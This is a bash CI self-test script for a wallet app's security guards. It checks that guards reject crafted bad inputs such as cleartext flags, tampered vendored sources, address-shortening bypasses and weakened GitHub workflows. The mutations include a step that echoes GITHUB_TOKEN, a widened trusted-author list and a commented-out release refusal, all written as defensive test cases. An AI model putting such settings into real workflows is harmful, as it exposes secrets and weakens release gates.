#!/usr/bin/env bash
# Checks the CI guards against broken inputs: each case must make its guard fail, and the real files must still pass. Needs yq and
# python3, no Gradle and no network. Runs in ci.yml when a script or a workflow changed (run-step.sh selftest), so a guard that stops rejecting a case fails a pull request.
#   check-cleartext-sources.sh   cleartext allowed outside src/debug/ (#1406, #1441)
#   check-brotli.sh              the vendored Brotli tree: every listed file matches, no file is unlisted, every C file CMake compiles is listed (#2094)
#   check-java-sources.sh        a Java source file the allowlist does not name with its exact SHA-256 (#2329)
#   check-release-log-identifiers.sh a release Log call naming a wallet id, key, path, address, xpub, txid or amount outside BuildConfig.DEBUG (#1905)
#   check-address-short.sh       a local short-address helper outside AddressGroups (#1684, #1766, #1767, #1768, #1769)
#   check-vault-entry-callers.sh a shipped file calls a vault entry point or the failure store without being listed (FS-655)
#   check-unlock-stretch.sh      the unlock path of Vault.kt stretches a password only through unlockSoftKey, and only unlockWithVaultKey builds the key-only gate (FS-655)
#   check-key-access-callers.sh  a shipped file calls withPrivateKey, builds an unscoped KeyAccess, signs with a chain primitive or, under chains/bitcoin/, casts to a KeyAccess type without being listed, or bitcoinReview builds an unscoped key holder (FS-657, #2658, #2656)
#   check-chains-dependencies.sh a chain module depends on an unlisted module or library, reaches shared, app or lumio, or puts testFixtures on main (FS-657)
#   check-owasp-suppressions.sh  a suppression pin in app/owasp-suppressions.xml that matches no resolved dependency (#4279, #4278)
#   check-fs-claims.sh           an FS document breaks a rule of the claims format, its evidence names, its README row or its issue text's citations (rules 1 to 9, #660)
#   check-compose-test-rule.sh   a unit test imports the v1 Compose test rule (#4346)
#   check-refusal-echo.sh        a refusal text that repeats a value read from the request, a refusal that passes on an exception text, or a reader text handed on without its closed list (#2021)
#   check-workflow-guards.sh     comment-run trusted gate, release refusal order, signing environment, sign-job steps and the signing-script pin (#3651), release-needs-rebuild with its CMake flags, the always-run pr-ok, the nightly reproducible-build job, the pinned build-tools, NDK and signing-certificate digests, the jobs that can write a release and the check of the published release (#3826, #3827, #1944, #1407, #1408, #1442, #1451, #1465, #1470, #1481, #1482, #1493, #1531, #1532, #1581, #1604)
#   ci.yml secrets scan          (scan_guard) the scan step passes the base commit's ignore list and --ignore-gitleaks-allow, and reads the git directory (#3670)
#   check-release-cert.sh        the DER SHA-256 of apksigner's single PEM signing certificate, refusing v3.1 rotation, multiple signers and a crafted DN that injects a pinned digest line (GHSA-4f29-vvrj-jc8w)
#   sign-release.sh              the hash, secrets and version-code checks that come before the APK is signed (#1493), and the pinned build-tools (#3826)
#   install-ndk.sh               the NDK archive's SHA-256 and revision before it replaces the runner image's NDK (#3826)
#   check-published-release.sh   a published release that is not immutable or holds other files is deleted; one it cannot check is kept (#3827)
#   check-touches-lensly.py      a pull request that changes code shipped in Lensly without the label touches-lensly fails; an unreadable diff or label list fails; a push is not checked
#   scope.py                     a change selects only the guards, Lean files, modules and test classes it touches, and everything for the gate itself, a diff that fails or an empty list
#   islands-needed.sh            Kani runs for a change under islands/ other than islands/lean/ or Markdown, for a change to scripts/ci/run-step.sh, islands-needed.sh or ci.yml, a diff that fails or an empty base, and is skipped otherwise
#   kani-gate.sh                 the harnesses cargo kani lists are the ones islands/kani-gate.txt commits (#2596), free memory below 2 GB warns, and a gate over its time budget fails
#   run-step.sh require_unit_tests  every module has a *Test.kt under src/test/java or src/test/kotlin, not under resources (#1625)
#   check-release-dex-log.sh     a release APK that calls Log.v, d, i, w, e, wtf or println, and every input it cannot check (#4318, #4319)
#   check-dependency-verification.sh  a tracked file that switches Gradle dependency verification off or to lenient (#4397)
#
# Usage: scripts/ci/selftest-guards.sh

set -euo pipefail

root=$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)
cd "$root"
work=$(mktemp -d "${TMPDIR:-/tmp}/selftest-guards.XXXXXX")
trap 'rm -rf "$work"' EXIT

failed=0
fail() {
    echo "selftest-guards: FAIL: $*" >&2
    failed=1
}
# expect_fail <name> <command...> and expect_pass <name> <command...> run the guard quietly and compare its exit status. A rejection
# counts only when the guard says "error:", so a crash of the guard itself (a yq or python failure) is not mistaken for one.
expect_fail() {
    local name=$1 output
    shift
    if output=$("$@" 2>&1); then
        fail "$name was accepted"
    elif ! grep -q 'error:' <<<"$output"; then
        fail "$name made the guard stop without an error message: $output"
    fi
}
expect_pass() {
    local name=$1
    shift
    "$@" >/dev/null 2>&1 || fail "$name was rejected"
}

# --- check-cleartext-sources.sh: each variant is written into a fresh tree.
cleartext=$root/scripts/ci/check-cleartext-sources.sh
tree() {
    # tree <path> <xml attribute text>: a tree with one manifest-like file at <path>.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/$(dirname "$1")"
    printf '<manifest xmlns:android="http://schemas.android.com/apk/res/android" xmlns:a="http://schemas.android.com/apk/res/android">\n  <application %s/>\n</manifest>\n' "$2" >"$work/tree/$1"
}
mkdir "$work/tree"
expect_pass "a tree with no cleartext" "$cleartext" "$work/tree"
tree lumio/src/debug/res/xml/network_security_config.xml 'android:usesCleartextTraffic="true"'
expect_pass "cleartext in src/debug/" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="false"'
expect_pass "cleartext set to false" "$cleartext" "$work/tree"
tree lumio/build/intermediates/AndroidManifest.xml 'android:usesCleartextTraffic="true"'
expect_pass "a build directory" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="true"'
expect_fail "double quotes" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml "android:usesCleartextTraffic='true'"
expect_fail "single quotes" "$cleartext" "$work/tree"
tree app/src/main/res/xml/network_security_config.xml 'cleartextTrafficPermitted = "true"'
expect_fail "spaces around =" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="TRUE"'
expect_fail "upper case TRUE" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'a:usesCleartextTraffic="true"'
expect_fail "another namespace prefix" "$cleartext" "$work/tree"
tree shared/src/main/res/xml/network_security_config.xml 'cleartextTrafficPermitted="true"'
expect_fail "a shared resource" "$cleartext" "$work/tree"
tree lumio/src/release/AndroidManifest.xml 'android:usesCleartextTraffic="true"'
expect_fail "a release source set" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="@bool/cleartext"'
expect_fail "a resource reference that can resolve to true" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="${cleartext}"'
expect_fail "a manifest placeholder that can resolve to true" "$cleartext" "$work/tree"
tree lumio/src/main/res/src/debug/network_security_config.xml 'cleartextTrafficPermitted="true"'
expect_fail "a src/debug directory nested in a main source set" "$cleartext" "$work/tree"
tree lumio/src/main/res/xml/network_security_config.XML 'cleartextTrafficPermitted="true"'
expect_fail "an upper case .XML extension" "$cleartext" "$work/tree"
tree lumio/src/main/build/network_security_config.xml 'cleartextTrafficPermitted="true"'
expect_fail "a build directory inside src" "$cleartext" "$work/tree"
tree chains/ethereum/signer/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="true"'
expect_fail "a nested module" "$cleartext" "$work/tree"
tree chains/ethereum/signer/src/debug/AndroidManifest.xml 'android:usesCleartextTraffic="true"'
expect_pass "src/debug of a nested module" "$cleartext" "$work/tree"
tree lumio/src/main/AndroidManifest.xml 'android:usesCleartextTraffic="true"'
echo '<broken' >"$work/tree/lumio/src/main/res.xml"
rm "$work/tree/lumio/src/main/AndroidManifest.xml"
expect_fail "XML that cannot be parsed" "$cleartext" "$work/tree"
expect_pass "the repository sources" "$cleartext"

# --- check-brotli.sh: each case is a copy of the vendored Brotli tree and its CMakeLists.txt plus one change (#2094).
brotli=$root/scripts/ci/check-brotli.sh
brotli_tree() {
    rm -rf "$work/tree"
    mkdir -p "$work/tree/app/src/main/cpp"
    cp -R "$root/app/src/main/cpp/brotli" "$root/app/src/main/cpp/CMakeLists.txt" "$work/tree/app/src/main/cpp/"
}
brotli_tree
expect_pass "the vendored Brotli tree" "$brotli" "$work/tree"
brotli_tree
printf 'int extra;\n' >"$work/tree/app/src/main/cpp/brotli/enc/extra.c"
expect_fail "an unlisted C file in the encoder directory that CMake compiles" "$brotli" "$work/tree"
brotli_tree
printf 'int extra;\n' >"$work/tree/app/src/main/cpp/brotli/include/brotli/extra.h"
expect_fail "an unlisted header in the public include directory" "$brotli" "$work/tree"
brotli_tree
mkdir -p "$work/tree/app/src/main/cpp/brotli/dec"
printf 'int extra;\n' >"$work/tree/app/src/main/cpp/brotli/dec/extra.c"
expect_fail "an unlisted file in a directory CMake does not compile" "$brotli" "$work/tree"
brotli_tree
printf '// changed\n' >>"$work/tree/app/src/main/cpp/brotli/common/context.c"
expect_fail "a listed file that differs from upstream" "$brotli" "$work/tree"
brotli_tree
rm "$work/tree/app/src/main/cpp/brotli/common/context.c"
expect_fail "a listed file that is missing" "$brotli" "$work/tree"
brotli_tree
rm "$work/tree/app/src/main/cpp/CMakeLists.txt"
expect_fail "a tree without its CMakeLists.txt" "$brotli" "$work/tree"
# --- kani-version.sh: a cargo-kani that reports another version, or none, is rejected (#2240).
kanibin=$work/kani-bin
mkdir -p "$kanibin"
kani_stub() {
    printf '#!/usr/bin/env bash\necho "Kani Rust Verifier %s (cargo plugin)"\n' "$1" >"$kanibin/cargo-kani"
    chmod +x "$kanibin/cargo-kani"
}
kani_stub 0.67.0
expect_fail "a cargo-kani of another version" env PATH="$kanibin:$PATH" "$root/scripts/ci/kani-version.sh" 0.68.0
kani_stub 0.68.0
expect_pass "a cargo-kani of the pinned version" env PATH="$kanibin:$PATH" "$root/scripts/ci/kani-version.sh" 0.68.0
expect_fail "no cargo-kani on PATH" env PATH="$work/no-kani" /bin/bash "$root/scripts/ci/kani-version.sh" 0.68.0

# --- UPSTREAM.sha256 names the upstream c/ path of each vendored directory (#2095): a reviewer who follows it must not get a 404.
for dir in common enc include/brotli; do
    grep -q "c/$dir/" "$root/app/src/main/cpp/brotli/UPSTREAM.sha256" || fail "UPSTREAM.sha256 does not name the upstream path c/$dir/"
done

# --- check-java-sources.sh: each case is a copy of the vendored Brotli decoder plus one change (#2329).
java=$root/scripts/ci/check-java-sources.sh
java_tree() {
    rm -rf "$work/tree"
    mkdir -p "$work/tree/shared/src/main/java/org/brotli"
    cp -R "$root/shared/src/main/java/org/brotli/dec" "$work/tree/shared/src/main/java/org/brotli/"
    # Its own repository, so the build output it holds is ignored only where the case writes a .gitignore (#2454).
    git -C "$work/tree" init -q
}
java_stray() {
    # java_stray <path>: the decoder plus one Java file at <path>.
    java_tree
    mkdir -p "$work/tree/$(dirname "$1")"
    printf 'package app.lensly.core.registry;\nclass Stray {}\n' >"$work/tree/$1"
}
java_tree
expect_pass "the vendored Brotli decoder alone" "$java" "$work/tree"
java_stray shared/build/generated/source/Stray.java
printf 'build/\n' >"$work/tree/.gitignore"
expect_pass "a Java file in a build directory git ignores" "$java" "$work/tree"
java_stray shared/build/generated/source/Stray.java
expect_fail "a Java file in a build directory git does not ignore" "$java" "$work/tree"
java_stray chains/evm/signer/src/main/java/app/lensly/core/registry/Stray.java
expect_fail "a Java file in a chain module" "$java" "$work/tree"
java_stray chains/evm/signer/src/main/kotlin/app/lensly/core/registry/Stray.java
expect_fail "a Java file in a Kotlin source directory" "$java" "$work/tree"
java_stray shared/src/main/java/org/brotli/dec/Stray.java
expect_fail "a new Java file beside the decoder" "$java" "$work/tree"
java_stray app/src/test/java/app/Stray.JAVA
expect_fail "an upper case .JAVA extension in a test source set" "$java" "$work/tree"
java_stray app/src/main/java/build/Stray.java
expect_fail "a build directory inside src" "$java" "$work/tree"
java_stray tools/gen/Stray.java
expect_fail "a Java file outside any src directory" "$java" "$work/tree"
java_tree
printf '// changed\n' >>"$work/tree/shared/src/main/java/org/brotli/dec/Decode.java"
expect_fail "a changed decoder file" "$java" "$work/tree"
java_tree
rm "$work/tree/shared/src/main/java/org/brotli/dec/Decode.java"
expect_fail "a listed file that is missing" "$java" "$work/tree"
java_tree
mkdir -p "$work/tree/build" "$work/tree/app/src/main/java"
printf 'package app;\nclass Evil {}\n' >"$work/tree/build/Evil.java"
printf 'build/\n' >"$work/tree/.gitignore"
ln -s ../../../../build "$work/tree/app/src/main/java/evil"
expect_fail "a symlink to a build directory, with a Java file that git ignores" "$java" "$work/tree"
expect_pass "the repository sources" "$java"

# --- check-address-short.sh: each variant is a Kotlin file written into a fresh tree.
address_short=$root/scripts/ci/check-address-short.sh
kotlin() {
    # kotlin <path> <source line>: a tree with one Kotlin file at <path>.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/$(dirname "$1")"
    printf '%s\n' "$2" >"$work/tree/$1"
}
kotlin app/src/main/java/A.kt 'fun shortAddress(a: String) = AddressGroups.short(a)'
expect_pass "a call of AddressGroups" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt 'fun shortAddress(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_fail "a take, ellipsis and takeLast helper" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt 'fun shorten(a: String) = "${a.take(10)}...${a.takeLast(6)}"'
expect_fail "a three dot helper" "$address_short" "$work/tree"
kotlin shared/src/main/java/A.kt 'fun shorten(a: String) = a.substring(0, 6) + "…"'
expect_fail "a substring helper" "$address_short" "$work/tree"
kotlin chains/evm/signer/src/main/kotlin/A.kt 'val label = name.take(8) + "…"'
expect_pass "a cut of a name with no takeLast" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun shortAddress(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_fail "a Lumio source" "$address_short" "$work/tree"
kotlin lumio/src/test/java/A.kt 'fun shortAddress(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_pass "a Lumio test source" "$address_short" "$work/tree"
kotlin app/src/test/java/A.kt 'fun shortAddress(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_pass "a test source" "$address_short" "$work/tree"
kotlin core/model/src/main/kotlin/app/airvault/core/model/AddressGroups.kt 'fun short(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_pass "AddressGroups itself" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt $'fun shortAddress(a: String): String {\n    val head = a.take(6)\n    val tail = a.takeLast(4)\n    return head + "…" + tail\n}'
expect_fail "a take, ellipsis and takeLast helper over several lines" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt 'fun shortAddress(a: String) = a.take (6) + "…" + a.takeLast(4)'
expect_fail "a spaced take call" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt 'fun shortAddress(a: String) = a.take(6) + "\u2026" + a.takeLast(4)'
expect_fail "an ellipsis written as a \\u2026 escape" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt $'const val ELLIPSIS = "…"\nfun shortAddress(a: String) = a.take(6) + ELLIPSIS + a.takeLast(4)'
expect_fail "an ellipsis held in a constant" "$address_short" "$work/tree"
kotlin app/src/main/java/A.java 'String shortAddress(String a) { return a.substring(0, 6) + "…"; }'
expect_fail "a Java substring helper" "$address_short" "$work/tree"
kotlin app/src/release/java/A.kt 'fun shortAddress(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_fail "a release source set" "$address_short" "$work/tree"
for exempt in core/model/src/main/kotlin/app/airvault/core/model/AddressGroups.kt chains/solana/signer/src/main/kotlin/app/airvault/chains/solana/signer/SolanaReview.kt app/src/main/java/app/lensly/ui/sign/ReviewBlocks.kt; do
    kotlin "$exempt" 'fun shortEvm(a: String) = a.take(6) + "…" + a.takeLast(4)'
    expect_fail "a 0x helper in $(basename "$exempt")" "$address_short" "$work/tree"
done
kotlin app/src/main/java/app/lensly/ui/sign/ReviewBlocks.kt $'internal fun shortAddress(a: String) = "${a.take(10)}...${a.takeLast(6)}"\nfun shortEvm(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_fail "a 0x helper after an exempt function in the same file" "$address_short" "$work/tree"
# Other spellings of the slicing calls (#1766), a helper split over functions (#1767), code after an exempt function (#1768) and an ellipsis that is not a plain literal (#1769).
reviewblocks=app/src/main/java/app/lensly/ui/sign/ReviewBlocks.kt
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + "…" + a.dropLast(38)'
expect_fail "a take and dropLast helper" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + "…" + a.drop(38)'
expect_fail "a take and drop helper" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.substring(0, 0x6) + "…" + a.substring(38)'
expect_fail "a hex substring and substring helper" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String, n: Int) = a.substring(0, n) + "…" + a.takeLast(4)'
expect_fail "a substring to a lowercase name and takeLast helper" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = String.format("%.6s…%.4s", a, a)'
expect_fail "a String.format width helper" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.slice(0..5) + "…" + a.removeRange(0, 38)'
expect_fail "a slice and removeRange helper" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'fun head(a: String) = a.take(6)\nfun tail(a: String) = a.takeLast(4)\nfun s(a: String) = head(a) + "…" + tail(a)'
expect_fail "a helper split over head, tail and joiner functions" "$address_short" "$work/tree"
# A chunked head and tail (#2007) and a replaceRange cut (#2007).
kotlin lumio/src/main/java/A.kt $'fun head(a: String) = a.chunked(4).first()\nfun tail(a: String) = a.chunked(4).last()\nfun s(a: String) = head(a) + "…" + tail(a)'
expect_fail "a chunked first and last helper" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt 'fun s(a: String) = a.replaceRange(6, a.length - 4, "…")'
expect_fail "a replaceRange helper" "$address_short" "$work/tree"
kotlin app/src/main/java/A.kt 'fun groups(a: String) = a.chunked(4).joinToString(" ")'
expect_pass "chunked groups with no ellipsis" "$address_short" "$work/tree"
kotlin "$reviewblocks" $'internal fun shortAddress(a: String) = "${a.take(10)}...${a.takeLast(6)}"\nval shortEvm = { a: String -> a.take(6) + "…" + a.takeLast(4) }'
expect_fail "a lambda after an exempt function" "$address_short" "$work/tree"
kotlin "$reviewblocks" $'internal fun shortAddress(a: String) = "${a.take(10)}...${a.takeLast(6)}"\nval o = fun(a: String) = a.take(6) + "…" + a.takeLast(4)'
expect_fail "an anonymous function after an exempt function" "$address_short" "$work/tree"
kotlin "$reviewblocks" $'internal fun shortAddress(a: String) = "${a.take(10)}...${a.takeLast(6)}"\nfun shortAddress(a: Int) = a.toString().take(6) + "…" + a.toString().takeLast(4)'
expect_fail "an overload of an exempt function" "$address_short" "$work/tree"
kotlin "$reviewblocks" $'internal fun shortAddress(a: String): String {\n    return "${a.take(10)}...${a.takeLast(6)}"\n}\nval shortEvm = { a: String -> a.take(6) + "…" + a.takeLast(4) }'
expect_fail "a lambda after an exempt function with a block body" "$address_short" "$work/tree"
kotlin "$reviewblocks" $'internal fun shortAddress(a: String) = "${a.take(10)}...${a.takeLast(6)}"\n\nfun other(a: String) = a.length\nval n = 5'
expect_pass "an exempt function and plain code after it" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'val E = String(Character.toChars(0x2026))\nfun s(a: String) = a.take(6) + E + a.takeLast(4)'
expect_fail "an ellipsis built from Character.toChars" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'val E = ".." + "."\nfun s(a: String) = a.take(6) + E + a.takeLast(4)'
expect_fail "an ellipsis built from two strings" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'private const val E: String = "…"\nfun s(a: String) = a.take(6) + E + a.takeLast(4)'
expect_fail "an ellipsis in a typed constant" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + Typography.ellipsis + a.takeLast(4)'
expect_fail "Typography.ellipsis" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + 0x2026.toChar() + a.takeLast(4)'
expect_fail "an ellipsis written as 0x2026" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'/** Shows "a..." for a long name. */\nfun s(a: String) = a.take(6)\nfun t(a: String) = a.takeLast(4)\nfun r() = (0..5).map { it }'
expect_pass "an ellipsis in a comment and a range" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'fun name(a: String) = a.take(8) + "…"\nfun trim(a: String) = a.dropLast(1)'
expect_pass "a name cut and a dropLast with no tail slice to join" "$address_short" "$work/tree"
# Bypasses from #1790: an ellipsis constant in another file, a decimal code point, a tail cut by a hex literal, a variable, an extension or a
# function reference, a lower-case Typography.ellipsis, chunked, a regex replace with capture groups, and dots joined from strings.
two_files() {
    # two_files <source one> <source two>: a Lumio tree with each source in its own file.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/lumio/src/main/java"
    printf '%s\n' "$1" >"$work/tree/lumio/src/main/java/A.kt"
    printf '%s\n' "$2" >"$work/tree/lumio/src/main/java/B.kt"
}
two_files 'const val ELLIPSIS = "…"' 'fun s(a: String) = a.take(6) + ELLIPSIS + a.takeLast(4)'
expect_fail "an ellipsis constant declared in another file" "$address_short" "$work/tree"
two_files 'const val ELLIPSIS = "…"' 'fun s(a: String) = a.take(6) + ELLIPSIS'
expect_pass "an ellipsis constant in another file with one cut" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + 8230.toChar() + a.takeLast(4)'
expect_fail "an ellipsis built from the decimal 8230" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + "%c".format(8230) + a.takeLast(4)'
expect_fail "an ellipsis built by formatting 8230" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt "fun s(a: String) = a.take(6) + String(charArrayOf('.', '.', '.')) + a.takeLast(4)"
expect_fail "an ellipsis built from three dot characters" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + "." + "." + "." + a.takeLast(4)'
expect_fail "an ellipsis built from dot strings joined with +" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + ".".repeat(3) + a.takeLast(4)'
expect_fail "an ellipsis built with repeat(3)" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'fun head(a: String) = a.take(6)\nfun tail(a: String) = a.substring(0x26)\nfun s(a: String) = head(a) + "…" + tail(a)'
expect_fail "a tail cut written as substring(0x26)" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String): String { val rest = a.substring(38); return a.take(6) + "…" + rest }'
expect_fail "a tail cut held in a variable" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'fun String.tail(): String = substring(38)\nfun s(a: String) = a.take(6) + "…" + a.tail()'
expect_fail "a tail cut in an extension function" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt $'val tail: (String, Int) -> String = String::takeLast\nfun s(a: String) = a.take(6) + "…" + tail(a, 4)'
expect_fail "a tail cut by a takeLast function reference" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.take(6) + MaterialTheme.typography.ellipsis + a.takeLast(4)'
expect_fail "a lower case typography.ellipsis" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = a.chunked(6).first() + "…" + a.chunked(4).last()'
expect_fail "a chunked head and tail" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun count(a: List<Int>) = a.chunked(8).size'
expect_pass "chunked with no ellipsis" "$address_short" "$work/tree"
kotlin lumio/src/main/java/A.kt 'fun s(a: String) = Regex("^(.{6}).*(.{4})$").replace(a, "$1…$2")'
expect_fail "a regex replace with capture groups" "$address_short" "$work/tree"
expect_pass "the repository sources" "$address_short"

# --- check-refusal-echo.sh: each case is a fresh tree that holds a copy of the real EvmRequestParser.kt, changed in one place.
refusal_echo=$root/scripts/ci/check-refusal-echo.sh
parser=chains/evm/signer/src/main/kotlin/app/airvault/chains/evm/signer/EvmRequestParser.kt
echo_tree() {
    # echo_tree <python expression of t, the text of EvmRequestParser.kt>: a tree with the changed copy.
    rm -rf "$work/echo"
    mkdir -p "$work/echo/$(dirname "$parser")" "$work/echo/core" "$work/echo/shared/src/main" "$work/echo/app/src/main"
    python3 -I -c 'import sys; t = open(sys.argv[1]).read(); u = eval(sys.argv[3]); assert u != t or sys.argv[3] == "t"; open(sys.argv[2], "w").write(u)' \
        "$root/$parser" "$work/echo/$parser" "$1"
}
echo_tree 't'
expect_pass "the real EvmRequestParser.kt" "$refusal_echo" "$work/echo"
echo_tree 't.replace("ParseOutcome.Refused(INVALID_CHAIN_ID)", "ParseOutcome.Refused(\"chain id $id is not valid\")")'
expect_fail "a chain ID refusal that repeats the scanned chain ID" "$refusal_echo" "$work/echo"
echo_tree 't.replace("ParseOutcome.Refused(INVALID_CHAIN_ID)", "ParseOutcome.Refused(\n                \"chain id $id is not valid\",\n            )")'
expect_fail "a refusal whose text starts on the next line" "$refusal_echo" "$work/echo"
echo_tree 't.replace("ParseOutcome.Refused(INVALID_CHAIN_ID)", "ParseOutcome.Refused(\"chain id ${request.chainId} is not valid\")")'
expect_fail "a refusal that repeats a scanned value in braces" "$refusal_echo" "$work/echo"
echo_tree 't.replace("catch (_: WireException) {\n            return ParseOutcome.Refused(TOO_LARGE)", "catch (e: WireException) {\n            return ParseOutcome.Refused(e.message ?: TOO_LARGE)", 1)'
expect_fail "a refusal that passes on an exception text" "$refusal_echo" "$work/echo"
echo_tree 't'
mkdir -p "$work/echo/chains/evm/signer/src/test/kotlin"
printf 'val r = Refused("chain id $id is not valid")\n' >"$work/echo/chains/evm/signer/src/test/kotlin/T.kt"
expect_pass "a test source" "$refusal_echo" "$work/echo"
expect_pass "the repository sources" "$refusal_echo"
# One-file trees for the hand-on rule: a copy of the real file, changed in one place.
one_file_tree() {
    # one_file_tree <path> <python expression of t>: a tree that holds the changed copy of <path> alone.
    rm -rf "$work/hand"
    mkdir -p "$work/hand/$(dirname "$1")"
    python3 -I -c 'import sys; t = open(sys.argv[1]).read(); u = eval(sys.argv[3]); assert u != t or sys.argv[3] == "t"; open(sys.argv[2], "w").write(u)' \
        "$root/$1" "$work/hand/$1" "$2"
}
solana_parser=chains/solana/signer/src/main/kotlin/app/airvault/chains/solana/signer/SolanaRequestParser.kt
evm_review=chains/evm/signer/src/main/kotlin/app/airvault/chains/evm/signer/EvmReview.kt
one_file_tree "$solana_parser" 't'
expect_pass "the real SolanaRequestParser.kt" "$refusal_echo" "$work/hand"
one_file_tree "$solana_parser" 't.replace("ParseOutcome.Refused(SolanaRefusals.shown(decoded.reason))", "ParseOutcome.Refused(decoded.reason)")'
expect_fail "SolanaRequestParser passing the reader text on again" "$refusal_echo" "$work/hand"
one_file_tree "$evm_review" 't'
expect_pass "the real EvmReview.kt" "$refusal_echo" "$work/hand"
one_file_tree "$evm_review" 't.replace("throw Refusal(EvmRefusals.shown(result.reason))", "throw Refusal(result.reason)", 1)'
expect_fail "EvmReview rethrowing result.reason" "$refusal_echo" "$work/hand"

# --- check-workflow-guards.sh: each mutation is applied to a copy of the real workflows.
guards=$root/scripts/ci/check-workflow-guards.sh
mutate() {
    # mutate <file> <yq expression or "sed:<script>">: a fresh copy of the workflows with one change.
    rm -rf "$work/workflows"
    cp -R .github/workflows "$work/workflows"
    case "$2" in
        sed:*) sed -i.bak "${2#sed:}" "$work/workflows/$1" && rm "$work/workflows/$1.bak" ;;
        *) yq -i "$2" "$work/workflows/$1" ;;
    esac
    if cmp -s ".github/workflows/$1" "$work/workflows/$1"; then fail "the mutation of $1 changed nothing: $2"; fi
}
guard_with() { WORKFLOWS_DIR=$work/workflows "$guards"; }
expect_environment_error() {
    # expect_environment_error <name> <pattern>: the guard rejects the workflows and its message matches the pattern.
    local name=$1 output
    if output=$(guard_with 2>&1); then fail "$name was accepted"; elif ! grep -q "$2" <<<"$output"; then fail "$name was rejected for another reason: $output"; fi
}
expect_pass "the real workflows" "$guards"
rm -rf "$work/workflows"
cp -R .github/workflows "$work/workflows"
expect_pass "an unchanged copy of the workflows" guard_with
mutate release.yml '.jobs.other = {"runs-on": "ubuntu-24.04", "steps": [{"run": "echo ${{ secrets.GITHUB_TOKEN }}"}]}'
expect_fail "GITHUB_TOKEN read in release.yml, which lists only the keystore secrets" guard_with
mutate comment-run.yml 'sed:s/contains(fromJSON(.\[[^]]*\].), github.event.comment.author_association)/github.event.comment.author_association/'
expect_fail "a bare author_association" guard_with
mutate comment-run.yml 'sed:s/"OWNER","MEMBER","COLLABORATOR"/"OWNER","MEMBER","COLLABORATOR","NONE"/'
expect_fail "NONE in the trusted list" guard_with
mutate comment-run.yml 'sed:s/ || github.run_id }}/ }}/'
expect_fail "no per-run fallback" guard_with
mutate release.yml 'sed:s/^\( *\)if ! git merge-base/\1# if ! git merge-base/'
expect_fail "a commented-out refusal" guard_with
mutate release.yml '(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse")) | .run) = "true"'
{ echo '# git merge-base --is-ancestor "$GITHUB_SHA" origin/master'; cat "$work/workflows/release.yml"; } >"$work/release.yml"
mv "$work/release.yml" "$work/workflows/release.yml"
expect_fail "a refusal that only a YAML comment quotes" guard_with
mutate release.yml '(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse")) | .run) = "true" | .jobs.sign_lensly.steps += [{"name": "late", "run": "git merge-base --is-ancestor \"$GITHUB_SHA\" origin/master"}]'
expect_fail "a refusal after the keystore secret" guard_with
mutate release.yml '.jobs.sign_lensly.steps[0].env.EARLY = "${{ secrets.LENSLY_KEYSTORE_PASS }}"'
